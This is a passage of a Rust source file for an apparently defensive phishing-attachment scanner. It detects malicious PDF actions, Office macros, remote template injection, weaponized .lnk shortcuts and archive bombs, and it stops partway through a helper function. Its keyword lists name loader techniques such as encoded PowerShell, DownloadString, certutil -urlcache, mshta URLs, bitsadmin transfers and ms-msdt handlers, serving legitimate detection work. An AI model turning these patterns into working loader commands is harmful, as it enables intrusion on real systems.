// SPDX-License-Identifier: MPL-2.0

//! Pure-Rust, zero-`unsafe`, strictly bounded static analyzers for common
//! phishing attachment formats (`s8guard-core`):
//! - **PDF (`%PDF-`)**: detects high-confidence `/OpenAction` + `/Launch` or
//!   obfuscated `/JavaScript` execution payloads.
//! - **Office OLE2 & OOXML macros / remote templates**: inspects legacy OLE2
//!   documents, OOXML `vbaProject.bin`, and `*.xml.rels` external template
//!   injection (e.g. `ms-msdt:` / remote `attachedTemplate`).
//! - **ISO 9660 (`.iso`)**: zero-copy, cycle-safe pure-Rust in-memory volume
//!   reader that extracts embedded `.lnk`/`.exe`/`.vbs`/`.hta` lures without
//!   mounting the image.
//! - **TAR (`ustar`)**: strictly bounded in-memory TAR extractor with anti-slip
//!   entry validation.

use std::collections::HashSet;
use std::io::{Cursor, Read};

use s8guard_types::{DetectionSource, S8Error, ScanVerdict, ThreatSeverity};

use crate::unpacker::{validate_entry_name, ArchiveLimits, ArchiveTraversalAction};

/// Legacy OLE2 Compound Binary File magic bytes (`.doc`, `.xls`, `.ppt`, `vbaProject.bin`).
pub const OLE2_MAGIC: [u8; 8] = [0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];

/// 7-Zip archive magic header (`7z\xBC\xAF\x27\x1C`, `v1.7.0`).
pub const SEVENZ_MAGIC: [u8; 6] = [0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C];

/// Windows Shell Link (`.lnk`, MS-SHLLINK) header size + CLSID prefix (`v1.7.0`).
pub const LNK_MAGIC: [u8; 8] = [0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00];

/// Standard ISO 9660 logical block size in bytes.
const ISO_SECTOR_SIZE: usize = 2048;

/// Offset of the Primary Volume Descriptor (`sector 16`).
const ISO_PVD_OFFSET: usize = 16 * ISO_SECTOR_SIZE;

/// Maximum byte size inspected by the PDF/OLE2 static heuristic scanners (20 MiB).
const MAX_DOC_INSPECT_BYTES: usize = 20 * 1024 * 1024;

/// Maximum directory entries traversed inside an ISO 9660 image.
const MAX_ISO_ENTRIES: usize = 256;

/// Returns `true` if `bytes` begins with the PDF header (`%PDF-`).
#[must_use]
pub fn is_pdf_magic(bytes: &[u8]) -> bool {
    bytes.len() >= 5 && bytes.starts_with(b"%PDF-")
}

/// Returns `true` if `bytes` begins with the OLE2 Compound Binary magic header.
#[must_use]
pub fn is_ole2_magic(bytes: &[u8]) -> bool {
    bytes.len() >= OLE2_MAGIC.len() && bytes.starts_with(&OLE2_MAGIC)
}

/// Returns `true` if `bytes` contains an ISO 9660 Primary Volume Descriptor (`CD001` at `0x8001`).
#[must_use]
pub fn is_iso9660_magic(bytes: &[u8]) -> bool {
    bytes
        .get(ISO_PVD_OFFSET + 1..ISO_PVD_OFFSET + 6)
        .is_some_and(|sig| sig == b"CD001")
}

/// Returns `true` if `bytes` looks like a POSIX `ustar` TAR archive (`ustar` at offset 257).
#[must_use]
pub fn is_tar_magic(bytes: &[u8]) -> bool {
    bytes.len() >= 512 && bytes.get(257..262).is_some_and(|magic| magic == b"ustar")
}

/// Returns `true` if `bytes` begins with a GZIP deflate header (`1F 8B 08`).
#[must_use]
pub fn is_gzip_magic(bytes: &[u8]) -> bool {
    bytes.len() >= 10 && bytes[0] == 0x1F && bytes[1] == 0x8B && bytes[2] == 0x08
}

/// Returns `true` if `bytes` begins with the 7-Zip signature (`37 7A BC AF 27 1C`).
#[must_use]
pub fn is_7z_magic(bytes: &[u8]) -> bool {
    bytes.len() >= SEVENZ_MAGIC.len() && bytes.starts_with(&SEVENZ_MAGIC)
}

/// Returns `true` if `bytes` begins with the Windows `.lnk` (MS-SHLLINK) header + CLSID.
#[must_use]
pub fn is_lnk_magic(bytes: &[u8]) -> bool {
    bytes.len() >= 76 && bytes.starts_with(&LNK_MAGIC)
}

/// Static heuristic check for high-confidence malicious PDF actions (`/OpenAction` +
/// `/Launch` or dangerous `/JavaScript` sinks).
#[must_use]
pub fn inspect_pdf_bytes(bytes: &[u8]) -> Option<ScanVerdict> {
    if !is_pdf_magic(bytes) || bytes.len() > MAX_DOC_INSPECT_BYTES {
        return None;
    }

    let has_auto = contains_pdf_name(bytes, b"/openaction") || contains_pdf_name(bytes, b"/aa");
    if !has_auto {
        return None;
    }

    // 1. Auto-triggered OS command launch (`/OpenAction` + `/Launch`).
    if contains_pdf_name(bytes, b"/launch")
        && (contains_ascii_ci(bytes, b"cmd.exe")
            || contains_ascii_ci(bytes, b"powershell")
            || contains_ascii_ci(bytes, b"mshta")
            || contains_ascii_ci(bytes, b"wscript")
            || contains_pdf_name(bytes, b"/win"))
    {
        return Some(ScanVerdict::Malicious {
            threat_name: "Phish.PDF.AutoLaunchAction".to_string(),
            severity: ThreatSeverity::High,
            source: DetectionSource::Heuristic {
                score: 90,
                reasons: vec!["PDF combines /OpenAction with /Launch command execution".to_string()],
            },
        });
    }

    // 2. Auto-triggered JavaScript with active exploit/dropper APIs.
    let has_js = contains_pdf_name(bytes, b"/javascript") || contains_pdf_name(bytes, b"/js");
    if has_js
        && (contains_ascii_ci(bytes, b"exportdataobject")
            || contains_ascii_ci(bytes, b"app.launchurl")
            || (contains_ascii_ci(bytes, b"eval(") && contains_ascii_ci(bytes, b"unescape(")))
    {
        return Some(ScanVerdict::Malicious {
            threat_name: "Phish.PDF.AutoExecJavaScript".to_string(),
            severity: ThreatSeverity::High,
            source: DetectionSource::Heuristic {
                score: 85,
                reasons: vec![
                    "PDF combines /OpenAction with active /JavaScript payload execution"
                        .to_string(),
                ],
            },
        });
    }

    None
}

/// Static heuristic check for OLE2 Office documents or extracted `vbaProject.bin`
/// streams combining auto-exec VBA macros with shell/download execution APIs.
#[must_use]
pub fn inspect_ole2_macro_bytes(bytes: &[u8]) -> Option<ScanVerdict> {
    if !is_ole2_magic(bytes) || bytes.len() > MAX_DOC_INSPECT_BYTES {
        return None;
    }

    let has_vba = contains_ascii_ci(bytes, b"_vba_project")
        || contains_ascii_ci(bytes, b"vba_project_cur")
        || contains_ascii_ci(bytes, b"attribut vb_name")
        || contains_ascii_ci(bytes, b"attribute vb_name");
    if !has_vba {
        return None;
    }

    let has_auto = contains_ascii_ci(bytes, b"autoopen")
        || contains_ascii_ci(bytes, b"auto_open")
        || contains_ascii_ci(bytes, b"autoexec")
        || contains_ascii_ci(bytes, b"document_open")
        || contains_ascii_ci(bytes, b"workbook_open");
    if !has_auto {
        return None;
    }

    let exec_indicators: &[&[u8]] = &[
        b"wscript.shell",
        b"powershell",
        b"urldownloadtofile",
        b"msxml2.xmlhttp",
        b"adodb.stream",
        b"cmd.exe",
        b"createobject(\"shell",
    ];
    let hit_count = exec_indicators
        .iter()
        .filter(|pat| contains_ascii_ci(bytes, pat))
        .count();

    if hit_count >= 1 {
        return Some(ScanVerdict::Malicious {
            threat_name: "Macro.Office.SuspiciousAutoExec".to_string(),
            severity: ThreatSeverity::High,
            source: DetectionSource::Heuristic {
                score: 88,
                reasons: vec![
                    "Office OLE2/VBA macro combines auto-execution trigger with shell or downloader API"
                        .to_string(),
                ],
            },
        });
    }

    None
}

/// Inspects an individual unpacked OOXML member (e.g. `word/vbaProject.bin` or
/// `word/_rels/document.xml.rels`) for macro payloads and remote template injection.
#[must_use]
pub fn inspect_ooxml_member(member_path: &str, bytes: &[u8]) -> Option<ScanVerdict> {
    let lower = member_path.to_ascii_lowercase();

    if lower.ends_with("vbaproject.bin") {
        return inspect_ole2_macro_bytes(bytes);
    }

    if lower.ends_with(".rels") && bytes.len() <= 512 * 1024 {
        let xml = String::from_utf8_lossy(bytes);
        for tag in iter_relationship_tags(&xml) {
            let Some(target_mode) = extract_xml_attr(tag, "TargetMode") else {
                continue;
            };
            if !target_mode.trim().eq_ignore_ascii_case("external") {
                continue;
            }
            let Some(target) = extract_xml_attr(tag, "Target") else {
                continue;
            };
            let target_trimmed = target.trim();
            if target_trimmed.to_ascii_lowercase().contains("ms-msdt:") {
                return Some(ScanVerdict::Malicious {
                    threat_name: "Phish.Office.ExternalTemplateInjection".to_string(),
                    severity: ThreatSeverity::High,
                    source: DetectionSource::Heuristic {
                        score: 95,
                        reasons: vec![format!(
                            "OOXML relationship ({member_path}) invokes dangerous ms-msdt protocol handler"
                        )],
                    },
                });
            }

            let Some(rel_type) = extract_xml_attr(tag, "Type") else {
                continue;
            };
            let rel_type_lower = rel_type.trim().to_ascii_lowercase();
            let is_template_or_ole = rel_type_lower.ends_with("/attachedtemplate")
                || rel_type_lower.ends_with("/oleobject")
                || rel_type_lower.ends_with("/frame");

            if is_template_or_ole && is_suspicious_remote_office_target(target_trimmed) {
                return Some(ScanVerdict::Malicious {
                    threat_name: "Phish.Office.ExternalTemplateInjection".to_string(),
                    severity: ThreatSeverity::High,
                    source: DetectionSource::Heuristic {
                        score: 90,
                        reasons: vec![format!(
                            "OOXML relationship ({member_path}) loads external remote template or OLE target"
                        )],
                    },
                });
            }
        }
    }

    None
}

/// Checks whether `bytes` contains a PDF name token (e.g. `b"/aa"`, `b"/js"`, `b"/openaction"`)
/// followed by a valid PDF delimiter/whitespace so URLs like `/js/app.js` or `/aa/` do not false-match.
fn contains_pdf_name(haystack: &[u8], needle_lower: &[u8]) -> bool {
    if needle_lower.is_empty() || haystack.len() < needle_lower.len() {
        return false;
    }
    for (idx, window) in haystack.windows(needle_lower.len()).enumerate() {
        if !window.eq_ignore_ascii_case(needle_lower) {
            continue;
        }
        // Preceding byte must not be an ASCII identifier character (avoids matching `foo/aa`).
        if idx > 0 {
            let prev = haystack[idx - 1];
            if prev.is_ascii_alphanumeric() || prev == b'_' || prev == b'-' || prev == b'.' {
                continue;
            }
        }
        // Following byte must be EOF or a PDF name terminator (whitespace or PDF delimiter,
        // deliberately excluding `/` so URL path segments like `/js/app.js` do not match).
        let next = haystack.get(idx + needle_lower.len()).copied();
        let valid_after = match next {
            None => true,
            Some(b) => {
                b.is_ascii_whitespace()
                    || matches!(b, b'<' | b'>' | b'[' | b']' | b'(' | b')' | b'%' | b'\0')
            }
        };
        if valid_after {
            return true;
        }
    }
    false
}

/// Yields the inner attribute slice of each `<Relationship ...>` XML tag in `xml`.
fn iter_relationship_tags(xml: &str) -> Vec<&str> {
    let mut tags = Vec::new();
    let bytes = xml.as_bytes();
    let mut i = 0usize;
    while i + 13 < bytes.len() {
        if bytes[i] == b'<'
            && bytes
                .get(i + 1..i + 13)
                .is_some_and(|s| s.eq_ignore_ascii_case(b"relationship"))
            && bytes
                .get(i + 13)
                .is_some_and(|&b| b.is_ascii_whitespace() || b == b'/' || b == b'>')
        {
            let start = i + 13;
            let mut j = start;
            let mut quote: Option<u8> = None;
            while j < bytes.len() {
                let b = bytes[j];
                match quote {
                    Some(q) if b == q => quote = None,
                    Some(_) => {}
                    None if b == b'"' || b == b'\'' => quote = Some(b),
                    None if b == b'>' => {
                        if let Some(slice) = xml.get(start..j) {
                            tags.push(slice);
                        }
                        i = j + 1;
                        break;
                    }
                    None => {}
                }
                j += 1;
            }
            if j >= bytes.len() {
                break;
            }
        } else {
            i += 1;
        }
    }
    tags
}

/// Extracts an XML attribute value (case-insensitive name) from a `<Relationship ...>` attribute slice.
fn extract_xml_attr<'a>(attrs: &'a str, name: &str) -> Option<&'a str> {
    let bytes = attrs.as_bytes();
    let name_bytes = name.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        while i < bytes.len() && (bytes[i].is_ascii_whitespace() || bytes[i] == b'/') {
            i += 1;
        }
        let key_start = i;
        while i < bytes.len()
            && !bytes[i].is_ascii_whitespace()
            && bytes[i] != b'='
            && bytes[i] != b'/'
            && bytes[i] != b'>'
        {
            i += 1;
        }
        let key = &bytes[key_start..i];
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() || bytes[i] != b'=' {
            continue;
        }
        i += 1;
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        let quote = bytes[i];
        if quote != b'"' && quote != b'\'' {
            while i < bytes.len() && !bytes[i].is_ascii_whitespace() {
                i += 1;
            }
            continue;
        }
        i += 1;
        let val_start = i;
        while i < bytes.len() && bytes[i] != quote {
            i += 1;
        }
        let val_end = i;
        if i < bytes.len() {
            i += 1;
        }
        if key.eq_ignore_ascii_case(name_bytes) {
            return attrs.get(val_start..val_end);
        }
    }
    None
}

/// Returns `true` only when an OOXML external template/OLE `Target` points to an untrusted
/// remote network location (`http(s)://` on a non-Microsoft/non-schema host, SMB UNC `\\host\`,
/// or network `file://host/...`). Local Word template paths (`file:///C:\...\Normal.dotm`)
/// and official Microsoft Office template domains return `false` to prevent false positives.
fn is_suspicious_remote_office_target(target: &str) -> bool {
    let trimmed = target.trim();
    let lower = trimmed.to_ascii_lowercase();

    // Direct SMB / UNC path (e.g. `\\attacker\share\template.dotm`).
    if trimmed.starts_with(r"\\") {
        let rest = trimmed.trim_start_matches('\\');
        let host = rest.split(['\\', '/']).next().unwrap_or("");
        return !host.is_empty() && !host.eq_ignore_ascii_case("localhost") && host != "127.0.0.1";
    }

    // `file://` URI: local paths like `file:///C:\Users\...\Normal.dotm` or `file://localhost/...`
    // are standard Microsoft Word local template links and must never be flagged.
    // Only remote UNC/network hosts (`file://attacker/share/...` or `file:////attacker/...`) qualify.
    if let Some(rest) = lower.strip_prefix("file://") {
        if let Some(unc) = rest.strip_prefix("//") {
            let host = unc.split(['/', '\\']).next().unwrap_or("");
            return !host.is_empty()
                && !host.eq_ignore_ascii_case("localhost")
                && host != "127.0.0.1";
        }
        // Triple-slash (`file:///C:/...` or `file:///Users/...`) is always a local path.
        if rest.starts_with('/') {
            return false;
        }
        let host = rest.split(['/', '\\']).next().unwrap_or("");
        // Treat bare drive-letter forms (`file://c:/...`) and localhost as local.
        if host.is_empty()
            || host.eq_ignore_ascii_case("localhost")
            || host == "127.0.0.1"
            || (host.len() == 2
                && host.as_bytes()[0].is_ascii_alphabetic()
                && host.as_bytes()[1] == b':')
        {
            return false;
        }
        return true;
    }

    // HTTP/HTTPS remote template/OLE fetch: exclude official Office / OpenXML schema & gallery hosts.
    let authority = lower
        .strip_prefix("http://")
        .or_else(|| lower.strip_prefix("https://"));
    let Some(rest) = authority else {
        return false;
    };
    let host_port = rest.split(['/', '?', '#']).next().unwrap_or("");
    let host = host_port
        .rsplit('@')
        .next()
        .unwrap_or(host_port)
        .split(':')
        .next()
        .unwrap_or("");
    if host.is_empty() || host == "localhost" || host == "127.0.0.1" {
        return false;
    }

    const TRUSTED_OFFICE_HOSTS: &[&str] = &[
        "schemas.openxmlformats.org",
        "schemas.microsoft.com",
        "templates.office.com",
        "office.microsoft.com",
        "office365.com",
        "office.com",
        "microsoft.com",
        "live.com",
        "sharepoint.com",
        "purl.org",
        "w3.org",
    ];
    let is_trusted_host = TRUSTED_OFFICE_HOSTS
        .iter()
        .any(|&domain| host == domain || host.ends_with(&format!(".{domain}")));

    !is_trusted_host
}

/// Zero-copy, bounded ISO 9660 image inspector invoking `on_member(display_path, slice)`
/// for every embedded regular file (capped by `limits`).
pub fn inspect_iso9660_bytes<F>(
    bytes: &[u8],
    container_label: &str,
    limits: &ArchiveLimits,
    mut on_member: F,
) -> Result<(), S8Error>
where
    F: FnMut(&str, &[u8]) -> Result<ArchiveTraversalAction, S8Error>,
{
    if !is_iso9660_magic(bytes) {
        return Ok(());
    }
    let root_record = match bytes.get(ISO_PVD_OFFSET + 156..ISO_PVD_OFFSET + 190) {
        Some(slice) => slice,
        None => return Ok(()),
    };
    let root_lba = read_u32_le(root_record, 2).unwrap_or(0) as usize;
    let root_len = read_u32_le(root_record, 10).unwrap_or(0) as usize;
    if root_lba == 0 || root_len == 0 {
        return Ok(());
    }

    let max_entries = limits.max_entries.min(MAX_ISO_ENTRIES);
    let mut visited_dirs: HashSet<(usize, usize)> = HashSet::new();
    let mut stack: Vec<(usize, usize, usize, String)> =
        vec![(root_lba, root_len, 1, String::new())];
    let mut seen_entries: usize = 0;
    let mut total_bytes: u64 = 0;

    while let Some((dir_lba, dir_len, depth, prefix)) = stack.pop() {
        if depth > limits.max_depth as usize {
            continue;
        }
        if !visited_dirs.insert((dir_lba, dir_len)) {
            continue;
        }
        let Some(dir_start) = dir_lba.checked_mul(ISO_SECTOR_SIZE) else {
            continue;
        };
        let capped_dir_len = dir_len.min(2 * 1024 * 1024);
        let Some(dir_end) = dir_start.checked_add(capped_dir_len) else {
            continue;
        };
        let Some(dir_bytes) = bytes.get(dir_start..dir_end) else {
            continue;
        };

        let mut offset = 0usize;
        while offset < dir_bytes.len() {
            let rec_len = usize::from(dir_bytes[offset]);
            if rec_len == 0 {
                // Advance to the next 2048-byte sector boundary.
                let next_sector = ((offset / ISO_SECTOR_SIZE) + 1) * ISO_SECTOR_SIZE;
                if next_sector <= offset || next_sector >= dir_bytes.len() {
                    break;
                }
                offset = next_sector;
                continue;
            }
            if rec_len < 34 || offset + rec_len > dir_bytes.len() {
                break;
            }
            let rec = &dir_bytes[offset..offset + rec_len];
            offset += rec_len;

            let flags = rec[25];
            let name_len = usize::from(rec[32]);
            if 33 + name_len > rec.len() {
                continue;
            }
            let raw_name = &rec[33..33 + name_len];
            // Skip `.` (0x00) and `..` (0x01) directory self/parent records.
            if raw_name == [0x00] || raw_name == [0x01] {
                continue;
            }
            let raw_str = String::from_utf8_lossy(raw_name);
            let clean_name = raw_str
                .split(';')
                .next()
                .unwrap_or(&raw_str)
                .trim_end_matches('.')
                .to_string();
            if clean_name.is_empty() {
                continue;
            }

            let entry_lba = read_u32_le(rec, 2).unwrap_or(0) as usize;
            let entry_len = read_u32_le(rec, 10).unwrap_or(0) as usize;
            let rel_path = if prefix.is_empty() {
                clean_name
            } else {
                format!("{prefix}/{clean_name}")
            };

            let is_dir = (flags & 0x02) != 0;
            if is_dir {
                if depth < limits.max_depth as usize {
                    stack.push((entry_lba, entry_len, depth + 1, rel_path));
                }
                continue;
            }

            seen_entries += 1;
            if seen_entries > max_entries {
                break;
            }
            if entry_len as u64 > limits.max_single_entry_bytes {
                continue;
            }
            total_bytes = total_bytes.saturating_add(entry_len as u64);
            if total_bytes > limits.max_total_extract_bytes {
                return Err(S8Error::ArchiveBombDetected {
                    reason: format!(
                        "ISO image {container_label} exceeded total extraction limit ({} bytes)",
                        limits.max_total_extract_bytes
                    ),
                });
            }

            let Some(file_start) = entry_lba.checked_mul(ISO_SECTOR_SIZE) else {
                continue;
            };
            let Some(file_end) = file_start.checked_add(entry_len) else {
                continue;
            };
            let Some(file_slice) = bytes.get(file_start..file_end) else {
                continue;
            };

            let breadcrumb = format!("{container_label}!{rel_path}");
            if matches!(
                on_member(&breadcrumb, file_slice)?,
                ArchiveTraversalAction::Stop
            ) {
                return Ok(());
            }
        }
    }

    Ok(())
}

/// Strictly bounded POSIX TAR in-memory archive inspector with anti-path-slip
/// validation and total extracted-byte enforcement.
pub fn inspect_tar_bytes<F>(
    bytes: &[u8],
    container_label: &str,
    limits: &ArchiveLimits,
    mut on_member: F,
) -> Result<(), S8Error>
where
    F: FnMut(&str, &[u8]) -> Result<ArchiveTraversalAction, S8Error>,
{
    if !is_tar_magic(bytes) {
        return Ok(());
    }
    let mut archive = tar::Archive::new(Cursor::new(bytes));
    let entries = match archive.entries() {
        Ok(e) => e,
        Err(_) => return Ok(()),
    };

    let mut count = 0usize;
    let mut total_extracted: u64 = 0;

    for entry_res in entries {
        let mut entry = match entry_res {
            Ok(e) => e,
            Err(_) => break,
        };
        if !entry.header().entry_type().is_file() {
            continue;
        }
        count += 1;
        if count > limits.max_entries {
            return Err(S8Error::ArchiveBombDetected {
                reason: format!(
                    "TAR archive {container_label} exceeded max entry count ({})",
                    limits.max_entries
                ),
            });
        }
        let raw_name = entry
            .path()
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_default();
        validate_entry_name(&raw_name, container_label)?;
        let declared = entry.size();
        if declared > limits.max_single_entry_bytes {
            continue;
        }
        if total_extracted.saturating_add(declared) > limits.max_total_extract_bytes {
            return Err(S8Error::ArchiveBombDetected {
                reason: format!(
                    "TAR archive {container_label} exceeded total extraction limit ({} bytes)",
                    limits.max_total_extract_bytes
                ),
            });
        }

        let mut buf = Vec::new();
        let read_cap = limits.max_single_entry_bytes.saturating_add(1);
        let mut limited = (&mut entry).take(read_cap);
        if limited.read_to_end(&mut buf).is_err() {
            continue;
        }
        if buf.len() as u64 > limits.max_single_entry_bytes {
            continue;
        }
        total_extracted = total_extracted.saturating_add(buf.len() as u64);
        if total_extracted > limits.max_total_extract_bytes {
            return Err(S8Error::ArchiveBombDetected {
                reason: format!(
                    "TAR archive {container_label} exceeded total extraction limit ({} bytes)",
                    limits.max_total_extract_bytes
                ),
            });
        }

        let breadcrumb = format!("{container_label}!{raw_name}");
        if matches!(on_member(&breadcrumb, &buf)?, ArchiveTraversalAction::Stop) {
            return Ok(());
        }
    }

    Ok(())
}

/// Strictly bounded pure-memory GZIP / `.tar.gz` inspector with anti-gzip-bomb
/// total-byte and expansion-ratio enforcement (`v1.6.0`).
pub fn inspect_gzip_bytes<F>(
    bytes: &[u8],
    container_label: &str,
    limits: &ArchiveLimits,
    mut on_member: F,
) -> Result<(), S8Error>
where
    F: FnMut(&str, &[u8]) -> Result<ArchiveTraversalAction, S8Error>,
{
    if !is_gzip_magic(bytes) {
        return Ok(());
    }

    let compressed_len = (bytes.len() as u64).max(1);
    let max_bytes = limits
        .max_single_entry_bytes
        .min(limits.max_total_extract_bytes);
    let mut decoder = flate2::read::GzDecoder::new(Cursor::new(bytes));
    let mut out = Vec::new();
    let mut chunk = [0u8; 16 * 1024];

    loop {
        let n = match decoder.read(&mut chunk) {
            Ok(0) => break,
            Ok(n) => n,
            Err(_) => return Ok(()),
        };
        let next_len = (out.len() as u64).saturating_add(n as u64);
        if next_len > max_bytes {
            return Err(S8Error::ArchiveBombDetected {
                reason: format!(
                    "GZIP stream {container_label} exceeded extraction limit ({max_bytes} bytes)"
                ),
            });
        }
        if next_len >= limits.ratio_check_min_bytes
            && next_len / compressed_len > limits.max_expansion_ratio
        {
            return Err(S8Error::ArchiveBombDetected {
                reason: format!(
                    "GZIP stream {container_label} exceeded expansion ratio ({}x > {}x)",
                    next_len / compressed_len,
                    limits.max_expansion_ratio
                ),
            });
        }
        if let Some(slice) = chunk.get(..n) {
            out.extend_from_slice(slice);
        }
    }

    if out.is_empty() {
        return Ok(());
    }

    // Automatically chain into TAR inspection for `.tar.gz` / `.tgz` archives.
    if is_tar_magic(&out) {
        return inspect_tar_bytes(&out, container_label, limits, on_member);
    }

    let inner_label = format!("{container_label}!gunzip");
    let _ = on_member(&inner_label, &out)?;
    Ok(())
}

/// Strictly bounded pure-memory 7-Zip (`.7z`) inspector with anti-7z-bomb
/// entry-count, single-entry, cumulative-size, expansion-ratio, and path-traversal
/// enforcement (`v1.7.0`). Zero disk writes.
pub fn inspect_7z_bytes<F>(
    bytes: &[u8],
    container_label: &str,
    limits: &ArchiveLimits,
    mut on_member: F,
) -> Result<(), S8Error>
where
    F: FnMut(&str, &[u8]) -> Result<ArchiveTraversalAction, S8Error>,
{
    if !is_7z_magic(bytes) {
        return Ok(());
    }

    let compressed_len = (bytes.len() as u64).max(1);
    let mut reader =
        match sevenz_rust2::ArchiveReader::new(Cursor::new(bytes), sevenz_rust2::Password::empty())
        {
            Ok(r) => r,
            Err(_) => return Ok(()),
        };

    let mut total_extracted: u64 = 0;
    let mut entry_count: usize = 0;
    let mut bomb_error: Option<S8Error> = None;
    let mut stop_early = false;

    let _ = reader.for_each_entries(|entry, data_reader| {
        if stop_early || bomb_error.is_some() {
            return Ok(false);
        }
        if entry.is_directory() {
            return Ok(true);
        }
        entry_count = entry_count.saturating_add(1);
        if entry_count > limits.max_entries {
            bomb_error = Some(S8Error::ArchiveBombDetected {
                reason: format!(
                    "7z archive {container_label} exceeded max entry count ({})",
                    limits.max_entries
                ),
            });
            return Ok(false);
        }

        let raw_name = entry.name().to_string();
        if let Err(err) = validate_entry_name(&raw_name, container_label) {
            bomb_error = Some(err);
            return Ok(false);
        }

        let declared = entry.size();
        if declared > limits.max_single_entry_bytes {
            return Ok(true);
        }
        if total_extracted.saturating_add(declared) > limits.max_total_extract_bytes {
            bomb_error = Some(S8Error::ArchiveBombDetected {
                reason: format!(
                    "7z archive {container_label} exceeded total extraction limit ({} bytes)",
                    limits.max_total_extract_bytes
                ),
            });
            return Ok(false);
        }

        let mut buf = Vec::new();
        let mut chunk = [0u8; 16 * 1024];
        loop {
            let n = match data_reader.read(&mut chunk) {
                Ok(0) => break,
                Ok(n) => n,
                Err(_) => return Ok(true),
            };
            let next_entry_len = (buf.len() as u64).saturating_add(n as u64);
            let next_total = total_extracted.saturating_add(next_entry_len);
            if next_entry_len > limits.max_single_entry_bytes
                || next_total > limits.max_total_extract_bytes
            {
                bomb_error = Some(S8Error::ArchiveBombDetected {
                    reason: format!(
                        "7z archive {container_label} exceeded extraction limit ({} bytes)",
                        limits.max_total_extract_bytes
                    ),
                });
                return Ok(false);
            }
            if next_total >= limits.ratio_check_min_bytes
                && next_total / compressed_len > limits.max_expansion_ratio
            {
                bomb_error = Some(S8Error::ArchiveBombDetected {
                    reason: format!(
                        "7z archive {container_label} exceeded expansion ratio ({}x > {}x)",
                        next_total / compressed_len,
                        limits.max_expansion_ratio
                    ),
                });
                return Ok(false);
            }
            if let Some(slice) = chunk.get(..n) {
                buf.extend_from_slice(slice);
            }
        }

        total_extracted = total_extracted.saturating_add(buf.len() as u64);
        let breadcrumb = format!("{container_label}!{raw_name}");
        match on_member(&breadcrumb, &buf) {
            Ok(ArchiveTraversalAction::Stop) => {
                stop_early = true;
                Ok(false)
            }
            Ok(ArchiveTraversalAction::Continue) => Ok(true),
            Err(err) => {
                bomb_error = Some(err);
                Ok(false)
            }
        }
    });

    if let Some(err) = bomb_error {
        return Err(err);
    }
    Ok(())
}

/// Pure-Rust, zero-`unsafe` Windows `.lnk` (MS-SHLLINK) binary static analyzer (`v1.7.0`).
///
/// Extracts structured `StringData` (arguments, relative path, working dir) plus
/// UTF-16LE/ASCII fallback strings from `.lnk` payloads and flags high-confidence
/// weaponized shortcuts (encoded PowerShell, `mshta http`, `cmd /c` downloaders,
/// or remote WebDAV UNC payload launchers) without executing anything.
#[must_use]
pub fn inspect_lnk_bytes(bytes: &[u8]) -> Option<ScanVerdict> {
    if !is_lnk_magic(bytes) || bytes.len() > 2 * 1024 * 1024 {
        return None;
    }

    let mut extracted = extract_lnk_strings(bytes);
    if extracted.is_empty() {
        return None;
    }
    extracted.make_ascii_lowercase();

    // 1. PowerShell weaponized invocation inside shortcut arguments
    let has_ps = extracted.contains("powershell") || extracted.contains("pwsh");
    let has_ps_evil = extracted.contains("-enc")
        || extracted.contains("-encodedcommand")
        || extracted.contains("frombase64string")
        || extracted.contains("downloadstring")
        || extracted.contains("invoke-expression")
        || extracted.contains(" iex ")
        || extracted.contains("iex(")
        || (extracted.contains("-w hidden") || extracted.contains("-windowstyle hidden"))
            && (extracted.contains("http://")
                || extracted.contains("https://")
                || extracted.contains("bypass"));
    if has_ps && has_ps_evil {
        return Some(ScanVerdict::Malicious {
            threat_name: "Lure.LNK.PowerShellLoader".to_string(),
            severity: ThreatSeverity::High,
            source: DetectionSource::Heuristic {
                score: 94,
                reasons: vec![
                    "Windows .lnk shortcut invokes obfuscated/downloader PowerShell command"
                        .to_string(),
                ],
            },
        });
    }

    // 2. mshta / rundll32 / regsvr32 / certutil / bitsadmin LOLBin abuse
    let has_mshta_remote = extracted.contains("mshta")
        && (extracted.contains("http://")
            || extracted.contains("https://")
            || extracted.contains("javascript:")
            || extracted.contains("vbscript:"));
    let has_script_lolbin = (extracted.contains("regsvr32") && extracted.contains("/i:http"))
        || (extracted.contains("certutil") && extracted.contains("-urlcache"))
        || (extracted.contains("bitsadmin") && extracted.contains("/transfer"))
        || (extracted.contains("rundll32")
            && (extracted.contains("javascript:") || extracted.contains(r"\\")));
    let has_cmd_dropper = extracted.contains("cmd.exe")
        && (extracted.contains("/c") || extracted.contains("/k"))
        && (extracted.contains("http://")
            || extracted.contains("https://")
            || extracted.contains("curl ")
            || extracted.contains("powershell")
            || extracted.contains("mshta")
            || extracted.contains("certutil"));

    if has_mshta_remote || has_script_lolbin || has_cmd_dropper {
        return Some(ScanVerdict::Malicious {
            threat_name: "Lure.LNK.LOLBinExecution".to_string(),
            severity: ThreatSeverity::High,
            source: DetectionSource::Heuristic {
                score: 92,
                reasons: vec![
                    "Windows .lnk shortcut launches remote LOLBin payload (mshta/cmd/certutil/rundll32)"
                        .to_string(),
                ],
            },
        });
    }

    // 3. Remote WebDAV / SMB UNC executable target (`\\host\share\payload.exe|dll|vbs|hta|ps1`)
    if contains_remote_unc_executable(&extracted) {
        return Some(ScanVerdict::Suspicious {
            threat_name: "Lure.LNK.RemoteUncPayload".to_string(),
            score: 78,
            reasons: vec![
                "Windows .lnk shortcut points to an executable or script on a remote UNC/WebDAV share"
                    .to_string(),
            ],
        });
    }

    None
}

fn extract_lnk_strings(bytes: &[u8]) -> String {
    let mut combined = String::new();
    let link_flags = read_u32_le(bytes, 20).unwrap_or(0);
    let has_id_list = (link_flags & 0x0000_0001) != 0;
    let has_link_info = (link_flags & 0x0000_0002) != 0;
    let is_unicode = (link_flags & 0x0000_0080) != 0;

    let mut pos: usize = 76; // sizeof(ShellLinkHeader)
    if has_id_list {
        if let Some(id_size) = read_u16_le(bytes, pos) {
            pos = pos.saturating_add(2).saturating_add(usize::from(id_size));
        }
    }
    if has_link_info {
        if let Some(info_size) = read_u32_le(bytes, pos) {
            let info_end = pos.saturating_add(info_size as usize).min(bytes.len());
